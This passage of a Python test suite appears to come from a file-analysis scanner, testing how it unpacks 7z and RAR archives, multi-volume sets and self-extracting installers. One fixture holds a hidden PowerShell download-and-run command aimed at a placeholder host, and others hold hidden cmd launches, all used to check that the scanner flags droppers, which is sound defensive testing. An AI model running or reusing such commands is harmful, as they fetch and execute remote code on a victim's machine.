    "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"
    "XQAQAAAMgNYKAYJ6QDoAAA==")


def test_a_7z_packed_with_ppmd_is_unpacked(write, monkeypatch):
    began, glued = [], []
    restart, glue = ppmd.Model._restart, ppmd.Model._glue
    monkeypatch.setattr(ppmd.Model, "_restart", lambda s: (began.append(1), restart(s))[1])
    monkeypatch.setattr(ppmd.Model, "_glue", lambda s: (glued.append(1), glue(s))[1])
    report = analyse(write("a.7z", base64.b64decode(_PPMD_7Z)))
    files = {**_rar_files(), "wandering.bin": _wandering(9000)}
    assert {c.data["hashes"]["sha256"] for c in report.children} == \
        {_sha256_of(files[n]) for n in ("words.txt", "zeros.bin", "wandering.bin", "calls.exe")}
    assert not report.is_unfinished and len(began) > 2 and glued
    with pytest.raises(ValueError):
        sevenzip_module._step(b"\x03\x04\x01", b"", iter(()), 5)


def test_filters_cost_no_more_than_they_can(monkeypatch):
    """Thousands may be asked for on the same bytes, and each takes time."""
    ran = []
    out = rarlz._Output()
    out.file(1 << 20, False)
    for _ in range(3):
        out.add(0, 100, lambda data, at: (ran.append(at), data)[1])
    out.window += bytes(200)
    assert out.ready() == bytes(200) and ran == [0, 0, 0]
    for _ in range(500):
        out.add(0, 100, lambda data, at: (ran.append(at), data)[1])
    out.window += bytes(200)
    with pytest.raises(rarlz.Broken):
        out.ready()
    assert len(ran) == 3 + rarlz._MOST_ON_EACH_OTHER
    # Blocks of nothing are a place to stop too.
    data = _rar5([_rar5_file("a.bin", b"\x00\x5a\x00" * 5000, file_flags=0, size=10, packing=1 << 7)])
    archive, asked = rar.Archive(io.BytesIO(data)), []
    with pytest.raises(TimeoutError):
        next(archive.contents(archive.readable, lambda: asked.append(1) or len(asked) > 50))[1].read(1)


@pytest.mark.parametrize("seed", range(6))
def test_a_damaged_rar_costs_nothing_but_itself(seed):
    chance = random.Random(seed)
    for name, data in _RARS.items():
        data = bytearray(base64.b64decode(data))
        for _ in range(4):
            data[chance.randrange(8, len(data))] = chance.randrange(256)
        with contextlib.suppress(ValueError, EOFError, struct.error):
            archive = rar.Archive(io.BytesIO(data))
            for _, content in archive.contents(archive.readable, lambda: False):
                out = 0
                with contextlib.suppress(ValueError, EOFError):
                    while out < 1 << 20 and (piece := content.read(65536)):
                        out += len(piece)


# --------------------------------------------- what a self-extracting archive starts (v0.7.47)


def _settings_7z(*lines, language=""):
    return (f";!@Install@!UTF-8{language}!\r\n" + "\r\n".join(lines) + "\r\n;!@InstallEnd@!\r\n").encode()


#: How 7-Zip's modules have the mark they look for, so as not to find themselves.
_MODULE_7Z = build_pe(imports=DEMO_IMPORTS, sections=[(".text", SECTION_CODE, _quiet(0x400)),
                                                      (".data", SECTION_DATA, b",!@Install@!UTF-8!\0,!@InstallEnd@!\0" + bytes(200))])


def _starts(report):
    found = [f for f in report.findings if f["key"] == "sfx_starts_by_itself"]
    return {e["name"]: e["value"] for e in found[0]["evidence"]} if found else None


@pytest.mark.parametrize("lines, starts", [
    (['Title="A, \\"quoted\\""', 'BeginPrompt="Sure?"', 'RunProgram="up.exe /S"'], {"starts": 1, "silent": 0}),
    (['ExecuteFile="up.exe"', 'ExecuteParameters="/q"', 'Progress="no"'], {"starts": 1, "silent": 1}),
    (['Progress="no"', 'BeginPrompt="Sure?"', 'RunProgram="up.exe"'], {"starts": 1, "silent": 0}),
    (['GUIMode="2"', 'RunProgram="nowait:HidCon:cmd /c a.cmd"', 'RunProgram="up.exe"', 'RunProgram=""'],
     {"starts": 2, "silent": 1, "hidden": 1}),
    (['RunProgram="fm20:hidcon:\\"%%T\\\\a b.cmd\\""'], {"starts": 1, "silent": 0, "hidden": 1}),
    (['RunProgram="C:\\\\hidcon:x.exe"'], {"starts": 1, "silent": 0}),
    (['; RunProgram="up.exe"', 'AutoInstall="up.exe"', 'Title="RunProgram=up.exe"'], None)])
def test_what_a_7z_behind_a_program_starts_is_said(write, lines, starts):
    report = analyse(write("a.exe", _STUB + _settings_7z(*lines) + _build_7z([("up.exe", _HELD)])))
    assert _starts(report) == starts
    settings = next(c for c in report.children if c.filename == "archive settings.txt")
    assert settings.data["hashes"]["sha256"] == _sha256_of("\r\n".join(lines).encode())
    if starts:
        found = _finding_of(report, "sfx_starts_by_itself")
        assert found["severity"] == "low" and "up.exe" not in found["detail"]
        assert ("shows nothing" in found["detail"]) == bool(starts["silent"])
        assert ("window hidden" in found["detail"]) == bool(starts.get("hidden") and not starts["silent"])
    # Its files are counted without it.
    assert "holding 1 file(s)" in _finding_of(report, "self_extracting")["detail"]


def test_a_7z_module_that_is_told_nothing_starts_setup_exe(write):
    """What 7-Zip's own module does, with no settings or none that say what."""
    for settings in (b"", _settings_7z('Title="only"')):
        for name, starts in (("Setup.exe", 1), ("sub/setup.exe", None), ("up.exe", None)):
            data = settings + _build_7z([(name, _HELD)])
            expected = {"starts": 1, "silent": 0} if starts else None
            assert _starts(analyse(write("a.exe", _MODULE_7Z + data))) == expected, (settings, name)
            # Another program does nothing of the kind.
            assert _starts(analyse(write("b.exe", _STUB + data))) is None
    said = _MODULE_7Z + _settings_7z('RunProgram="a.exe"', 'RunProgram="b.exe"') + _build_7z([("setup.exe", _HELD)])
    assert _starts(analyse(write("c.exe", said)))["starts"] == 2


def test_the_settings_of_a_7z_are_looked_for_where_its_module_does(write):
    settings, packed = _settings_7z('RunProgram="up.exe"'), _build_7z([("up.exe", _HELD)])
    inside = build_pe(imports=DEMO_IMPORTS, sections=[(".text", SECTION_CODE, _quiet(0x400)), (".data", SECTION_DATA, bytes(64) + settings + bytes(64))])
    behind = _settings_7z('RunProgram="up.exe"', language=":Language:1033") + b"\r\n" + \
        _settings_7z('RunProgram="up.exe"', 'RunProgram="b.exe"', language=":Language:1049")
    for data, starts in ((inside + packed, 1), (_STUB + packed + bytes(100) + settings, 1), (_STUB + behind + packed, 2),
                         (_STUB + settings + bytes(500) + _settings_7z('RunProgram="a"', 'RunProgram="b"') + packed, 1)):
        assert _starts(analyse(write("a.exe", data)))["starts"] == starts
    # What has no end, or a zero in it, the module does not take.
    for bad in (settings[:-20], settings.replace(b"up.", b"u\0.")):
        assert _starts(analyse(write("b.exe", _STUB + bad + packed))) is None
    section = build_pe(imports=DEMO_IMPORTS, sections=[(".text", SECTION_CODE, _quiet(0x400)), (".data", SECTION_DATA, bytes(64) + settings + packed + bytes(64))])
    assert _starts(analyse(write("c.exe", section)))["starts"] == 1
    twice = analyse(write("d.exe", _STUB + settings + packed + _build_7z([("b.txt", _TEXT)])))
    assert [c.filename for c in twice.children].count("archive settings.txt") == 1
    endless = settings[:settings.index(b";!@InstallEnd")]
    assert sfx_module.seven_zip(lambda at, size: endless[at:at + size], 100)[:2] == (
        {"starts": 0, "hidden": False, "silent": False, "deletes": 0}, b"")
    gone = _settings_7z('SelfDelete="1"', 'Delete="a.txt"', 'Delete=""', 'RunProgram="a"')
    assert sfx_module.seven_zip(lambda at, size: gone[at:at + size], 100)[0]["deletes"] == 2
    far = bytes(3 << 20) + settings + bytes(3 << 20)
    read = lambda at, size: far[at:at + size]
    assert sfx_module.seven_zip(read, (3 << 20) + len(settings))[0]["starts"] == 1
    assert sfx_module.seven_zip(read, 1 << 20)[0]["starts"] == 0


def test_a_command_in_the_settings_is_read_like_any_script(write):
    """Though the archive is encrypted, what it starts is not."""
    line = 'RunProgram="powershell -w hidden -nop -c \\"IEX (New-Object Net.WebClient).DownloadString(\'http://a.test/a.ps1\')\\""'
    report = analyse(write("a.exe", _STUB + _settings_7z(line) + _build_7z([("a.bin", _HELD)], encrypted=True)))
    settings, = report.children
    assert _finding_of(settings, "script_dropper")["severity"] == "medium"
    assert _finding_of(report, "archive_encrypted") and _starts(report) == {"starts": 1, "silent": 0}


def test_what_a_zip_made_by_winrar_starts_is_said(write):
    def packed(comment):
        out = io.BytesIO()
        with zipfile.ZipFile(out, "w") as z:
            z.writestr("up.exe", _HELD)
            z.comment = comment
        return out.getvalue()
    script = b";The comment below contains SFX script commands\r\n\r\nSetup=up.exe\r\nTempMode\r\nSilent=1\r\n"
    report = analyse(write("a.exe", _STUB + packed(script)))
    assert _starts(report) == {"starts": 1, "silent": 1}
    assert "archive script.txt" in [c.filename for c in report.children]
    for name, data in (("a.zip", packed(script)), ("b.exe", _STUB + packed(b"made on a Tuesday"))):
        report = analyse(write(name, data))
        assert _starts(report) is None and [c.filename for c in report.children] == ["up.exe"]


def _iexpress(run, after=b"<None>\0", show=0, cabinet=True, **more):
    named = {"RUNPROGRAM": run, "POSTRUNPROGRAM": after, "SHOWWINDOW": struct.pack("<I", show), "TITLE": b"Up\0", **more}
    if cabinet:
        named["CABINET"] = build_cab([("up.exe", _HELD)])
    return build_pe(imports=DEMO_IMPORTS, sections=[(".text", SECTION_CODE, _quiet(0x400))],
                    resources=[(3, _picture(63)), *((10, data, name) for name, data in named.items()), (10, b"other", 7)])


def test_what_an_iexpress_package_starts_is_said(write):
    report = analyse(write("a.exe", _iexpress(b"up.exe\0", b"cmd /c b.cmd\0", show=1, ADMQCMD=b"up.exe /q\0")))
    assert _starts(report) == {"starts": 2, "silent": 0, "hidden": 1}
    settings = next(c for c in report.children if c.filename == "package settings.txt")
    assert settings.data["hashes"]["sha256"] == _sha256_of(b"RUNPROGRAM=up.exe\r\nPOSTRUNPROGRAM=cmd /c b.cmd\r\nADMQCMD=up.exe /q\r\n")
    assert _sha256_of(_HELD) in {c.data["hashes"]["sha256"] for c in report.children}
    assert _starts(analyse(write("b.exe", _iexpress(b"up.exe\0")))) == {"starts": 1, "silent": 0}
    for none in (_iexpress(b"<None>\0"), _iexpress(b""), _iexpress(b"<NONE>\0", show=1)):
        report = analyse(write("c.exe", none))
        assert _starts(report) is None and [c.filename for c in report.children] == ["up.exe"]
    assert _starts(analyse(write("d.exe", _iexpress(b"up.exe\0", cabinet=False)))) is None
    assert sfx_module.iexpress({"RUNPROGRAM": b"up.exe"}) == ({}, b"")
    # A 7z with settings that say less, behind one, does not hide what it starts.
    both = _iexpress(b"up.exe\0", b"b.exe\0") + _settings_7z('Title="x"') + _build_7z([("a.txt", _TEXT)])
    assert _starts(analyse(write("e.exe", both)))["starts"] == 2


def test_named_resources_are_read_and_a_directory_that_lies_is_survived():
    program = _iexpress(b"up.exe\0")
    read = lambda at, size: program[at:at + size]
    found = resources_module.named(read, len(program), sfx_module.IEXPRESS)
    assert found["RUNPROGRAM"] == b"up.exe\0" and set(found) == {"RUNPROGRAM", "POSTRUNPROGRAM", "SHOWWINDOW", "CABINET"}
    assert resources_module.named(read, len(program), ("CABINET",), most=10) == {"CABINET": found["CABINET"][:10]}
    small = build_pe(resources=[(10, b"up.exe", "RunProgram"), (10, b"x", 7), (3, b"y", "CABINET")])
    assert resources_module.named(lambda at, size: small[at:at + size], len(small), sfx_module.IEXPRESS) == {"RUNPROGRAM": b"up.exe"}
    root, end = resources_module._directory(read, len(program))
    chance = random.Random(47)
    for _ in range(400):
        broken = bytearray(program)
        for _ in range(3):
            broken[chance.randrange(root, min(end, root + 600))] = chance.randrange(256)
        resources_module.named(lambda at, size: bytes(broken[at:at + size]), len(broken), sfx_module.IEXPRESS)
        resources_module.declared(lambda at, size: bytes(broken[at:at + size]), len(broken))
    assert resources_module.named(lambda at, size: b"", 0, ("A",)) == {}


def test_a_file_of_a_few_words_is_not_called_random(write):
    line = "The quick brown fox jumps over 12 lazy dogs, twice; then more."
    for size in (20, 60):
        report = analyse(write("a.txt", line[:size].encode()))
        assert "high_file_entropy" not in {f["key"] for f in report.findings}
        assert report.data["entropy"]["whole_file_finding_withheld"] == "too small to tell"
        assert "measuring the compression" not in cli.render_human(report)
    noise = random.Random(4).randbytes(256)
    assert "high_file_entropy" in {f["key"] for f in analyse(write("b.bin", noise)).findings}
    assert "high_file_entropy" not in {f["key"] for f in analyse(write("c.bin", noise[:255])).findings}
    packed = gzip.compress(random.Random(5).randbytes(20_000))
    assert "measuring the compression" in cli.render_human(analyse(write("a.gz", packed)))


# --------------------------------------------- archives cut into several files (v0.7.48)


def _packed_members(name):
    """The files of one of the archives above, as they are packed."""
    archive = rar.Archive(io.BytesIO(base64.b64decode(_RARS[name])))
    return [(m, archive._read(m.offset, m.packed)) for m in archive.members if m.packed]


def _cut_rar(version, members, sizes, numbered=True, first=True):
    """A set of volumes. `members` is (member, packed data), or (name, data)
    for one kept as it is; each volume has as much packed data as `sizes`
    says, and the last has the rest."""
    rows, sizes, out = [], list(sizes), []
    for member, data in members:
        if isinstance(member, str):
            member = rar.Member(member, len(data), crc=zlib.crc32(data), version=3 if version == 4 else 5)
        rows.append([member, data, False])
    while rows:
        room, blocks = sizes.pop(0) if sizes else 1 << 40, []
        while rows and room > 0:
            member, data, begun = rows[0]
            piece, rest = data[:room], data[room:]
            crc = zlib.crc32(piece) if rest else member.crc
            if version == 5:
                window = member.window.bit_length() - 18
                blocks.append(_rar5_file(member.name, piece, flags=8 * begun | 16 * bool(rest), size=member.size, crc=crc,
                                         packing=window << 10 | member.method << 7 | member.solid << 6))
            else:
                window = member.window.bit_length() - 17
                blocks.append(_rar4_file(member.name.encode("utf-8"), piece, flags=0x8000 | begun | 2 * bool(rest) | 16 * member.solid | window << 5,
                                         size=member.size, crc=crc, method=0x30 + member.method))
            room -= len(piece)
            rows[0] = [member, rest, True]
            if not rest:
                rows.pop(0)
        more = bool(rows)
        if version == 5:
            number = len(out)
            out.append(b"Rar!\x1a\x07\x01\x00" + _rar5_block(b"\x01\x00" + (b"\x03" + _vint5(number) if number else b"\x01"))
                       + b"".join(blocks) + _rar5_block(b"\x05\x00" + bytes([more])))
        else:
            flags = 1 | 0x10 * numbered | 0x100 * (first and not out)
            out.append(b"Rar!\x1a\x07\x00" + _rar4_block(0x73, flags, bytes(6)) + b"".join(blocks)
                       + (_rar4_block(0x7B, 0x4008 | more, struct.pack("<H", len(out))) if first else _rar4_block(0x7B, 0x4000 | more)))
    return out


def _numbered_names(count):
    return [f"a.part{i + 1}.rar" for i in range(count)]


def _old_names(count):
    return ["a.rar"] + [f"a.r{i:02d}" for i in range(count - 1)]


def _written(folder, names, parts):
    folder.mkdir(exist_ok=True)
    for name, part in zip(names, parts):
        (folder / name).write_bytes(part)
    return folder / names[0]


def _hashes(report):
    return {c.data["hashes"]["sha256"] for c in report.children}


@pytest.mark.parametrize("version, naming", [(5, _numbered_names), (4, _numbered_names), (4, _old_names)])
@pytest.mark.parametrize("sizes", [(300,), (700, 5, 5, 900), (1,), tuple([60] * 40)], ids=len)
def test_a_rar_cut_in_volumes_is_read_from_the_first(tmp_path, version, naming, sizes):
    members = _packed_members(f"rar {version}, solid")
    parts = _cut_rar(version, members, sizes, numbered=naming is _numbered_names)
    report = analyse(_written(tmp_path / "in", naming(len(parts)), parts))
    files = _rar_files()
    assert len(parts) > 1 and report.data["archive"]["volumes"] == {"read": len(parts)}
    assert _hashes(report) == {_sha256_of(files[m.name]) for m, _ in members if m.size}
    assert not report.thin()


@pytest.mark.parametrize("version", [4, 5])
def test_each_other_volume_reads_what_begins_in_it(tmp_path, version):
    noise = random.Random(48).randbytes(3000)
    members = [("a.txt", _TEXT[:900]), ("up.exe", _HELD), ("b.bin", noise), ("c.txt", b"at the end")]
    parts = _cut_rar(version, members, (2000, 9000, 9000))
    first = _written(tmp_path / "in", _numbered_names(4), parts)
    assert _hashes(analyse(first)) == {_sha256_of(d) for _, d in members}
    wanted = [None, set(), {_sha256_of(noise)}, {_sha256_of(b"at the end")}]
    for number in (1, 2, 3):
        report = analyse(first.parent / f"a.part{number + 1}.rar")
        assert _hashes(report) == wanted[number], number
        assert "begin in the one before" in " ".join(report.thin().values())
    # The third is finished in the fourth, and what else is there is not read twice.
    assert analyse(first.parent / "a.part3.rar").data["archive"]["volumes"] == {"read": 2}


def test_a_volume_that_is_not_the_next_one_is_not_taken_for_it(tmp_path):
    for version in (4, 5):
        members = [("a.txt", _TEXT[:900]), ("up.exe", _HELD), ("b.txt", b"behind it")]
        parts = _cut_rar(version, members, (2000, 9000))
        others = _cut_rar(version, [("other.exe", _HELD)], (2000, 9000))
        whole = {_sha256_of(d) for _, d in members}
        for name, second in (("none", None), ("another set", others[1]), ("the third", parts[2]), ("the first", parts[0]),
                             ("no archive", bytes(5000)), ("nothing", b""), ("one that is whole", _rar4([]) if version == 4 else _rar5([])),
                             ("the other kind", _cut_rar(9 - version, members, (2000, 9000))[1])):
            folder = tmp_path / f"{version} {name}"
            first = _written(folder, _numbered_names(3), parts)
            if second is None:
                (folder / "a.part2.rar").unlink()
            else:
                (folder / "a.part2.rar").write_bytes(second)
            report = analyse(first)
            assert report.data["archive"]["volumes"] == {"read": 1}, name
            assert "the next is not beside it" in " ".join(report.thin().values()), name
            assert whole & _hashes(report) == {_sha256_of(_TEXT[:900])}, name
        # Nothing goes on across the cut, and still there is more.
        parts = _cut_rar(version, [("a.txt", b"x" * 500), ("up.exe", _HELD)], (500,))
        first = _written(tmp_path / f"{version} even", _numbered_names(2), parts)
        assert _sha256_of(_HELD) in _hashes(analyse(first))
        for wrong in (None, _rar4([_rar4_file("up.exe", _HELD)]) if version == 4 else _rar5([_rar5_file("up.exe", _HELD)]),
                      _cut_rar(version, [("a.txt", b"x" * 501)], (500,))[1]):
            (first.parent / "a.part2.rar").unlink(missing_ok=True)
            if wrong:
                (first.parent / "a.part2.rar").write_bytes(wrong)
            report = analyse(first)
            assert "the next is not beside it" in " ".join(report.thin().values())
            assert report.data["archive"]["volumes"] == {"read": 1}
        # Behind the last one lies one of an older, longer set.
        old = _cut_rar(version, [("a.txt", b"x" * 500), ("b.txt", b"y" * 500), ("up.exe", _HELD)], (500, 500))
        first = _written(tmp_path / f"{version} old", _numbered_names(3), [*_cut_rar(version, [("a.txt", b"x" * 500), ("b.txt", b"y" * 500)], (500,)), old[2]])
        report = analyse(first)
        assert report.data["archive"]["volumes"] == {"read": 2} and not report.thin()
        # A header that is not as it was, in another than the first.
        (first.parent / "a.part2.rar").write_bytes((first.parent / "a.part2.rar").read_bytes().replace(b"b.txt", b"c.txt"))
        assert "1 header(s) do not have the checksum" in " ".join(analyse(first).thin().values())


def test_the_other_way_of_naming_is_tried_after_the_one_it_says(tmp_path):
    parts = _cut_rar(4, [("up.exe", _HELD)], (2000,))
    first = _written(tmp_path / "in", _old_names(2), parts)
    assert _hashes(analyse(first)) == {_sha256_of(_HELD)}
    for name in ("b.part1.rar", "b.part2.rar", "b.part1.r00"):
        (first.parent / name).write_bytes(parts[0])
    beside = volumes_module.Beside(first)
    assert [p.name for p in beside.after(Path("b.part1.rar"), True)] == ["b.part2.rar"]
    assert [p.name for p in beside.after(Path("b.part1.rar"), False)] == ["b.part1.r00"]
    archive = rar.Archive(io.BytesIO(parts[0]))
    assert archive.follow(lambda n: [io.BytesIO(parts[1])], lambda: True, True) == 0


def test_no_part_is_left_open(tmp_path, monkeypatch):
    """Windows does not delete a file that is."""
    made, real = [], volumes_module.Beside.__init__
    monkeypatch.setattr(volumes_module.Beside, "__init__", lambda self, *a, **k: (made.append(self), real(self, *a, **k))[1])
    first = _written(tmp_path / "in", _numbered_names(2), _cut_rar(5, [("up.exe", _HELD)], (2000,)))
    analyse(first)
    assert made[0]._names and all(beside._open is None for beside in made)


@pytest.mark.skipif(sys.platform == "win32", reason="making a link takes a right that few accounts have")
def test_a_link_beside_a_volume_is_not_followed(tmp_path):
    parts = _cut_rar(5, [("up.exe", _HELD)], (2000,))
    first = _written(tmp_path / "in", _numbered_names(1), parts)
    (tmp_path / "elsewhere").write_bytes(parts[1])
    (first.parent / "a.part2.rar").symlink_to(tmp_path / "elsewhere")
    assert analyse(first).data["archive"]["volumes"] == {"read": 1}
    (first.parent / "a.part2.rar").unlink()
    os.mkfifo(first.parent / "a.part2.rar")
    assert analyse(first).data["archive"]["volumes"] == {"read": 1}


def test_a_set_in_another_archive_or_behind_a_program_is_read_too(tmp_path, write):
    members = [("a.txt", _TEXT[:900]), ("up.exe", _HELD)]
    parts = _cut_rar(5, members, (2000, 9000))
    outer = analyse(write("mail.zip", _zip_bytes([(f"x/a.PART{i + 1}.rar", p) for i, p in enumerate(parts)])))
    first = next(c for c in outer.children if c.filename == "a.PART1.rar")
    assert _hashes(first) == {_sha256_of(d) for _, d in members}
    names = ["b.part1.exe", "b.part2.rar", "b.part3.rar"]
    program = analyse(_written(tmp_path / "in", names, [_STUB + parts[0], *parts[1:]]))
    assert _sha256_of(_HELD) in _hashes(program)


def test_a_part_seen_twice_is_read_with_its_own_set(write):
    """The same first part in two folders, and beside one of them the rest."""
    parts = _cut_rar(5, [("up.exe", _HELD)], (2000,))
    inner = [_zip_bytes([("a.part1.rar", parts[0])]), _zip_bytes([("a.part1.rar", parts[0]), ("a.part2.rar", parts[1])])]
    report = analyse(write("a.zip", _zip_bytes([("1.zip", inner[0]), ("2.zip", inner[1])])))
    assert _sha256_of(_HELD) in {r.data["hashes"]["sha256"] for r in _all_reports(report)}
    # And the other way round, the one alone does not get what the other has.
    report = analyse(write("b.zip", _zip_bytes([("1.zip", inner[1]), ("2.zip", inner[0])])))
    firsts = [r for r in _all_reports(report) if r.filename == "a.part1.rar"]
    assert [r.data["archive"]["volumes"]["read"] for r in firsts] == [2, 1]


@pytest.mark.parametrize("version", [4, 5])
def test_two_sets_of_the_same_names_are_not_mixed_up(write, version):
    noise = random.Random(481).randbytes(2500)
    sets = [_cut_rar(version, [("up.exe", _HELD)], (2000, 9000)), _cut_rar(version, [("b.bin", noise)], (900, 900)),
            _cut_rar(version, [("c.txt", b"c" * 500), ("d.txt", b"d" * 500), ("e.txt", b"e" * 500)], (500, 500)),
            _cut_rar(version, [("c.txt", b"C" * 500), ("d.txt", b"D" * 500), ("e.txt", b"E" * 500)], (500, 500))]
    wanted = [{_sha256_of(_HELD)}, {_sha256_of(noise)}, {_sha256_of(c * 500) for c in (b"c", b"d", b"e")},
              {_sha256_of(c * 500) for c in (b"C", b"D", b"E")}]
    for order in ((0, 1, 2, 3), (3, 1, 0, 2)):
        files = [(f"{i}/a.part{n + 1}.rar", part) for i in order for n, part in enumerate(sets[i])]
        report = analyse(write("a.zip", _zip_bytes(files)))
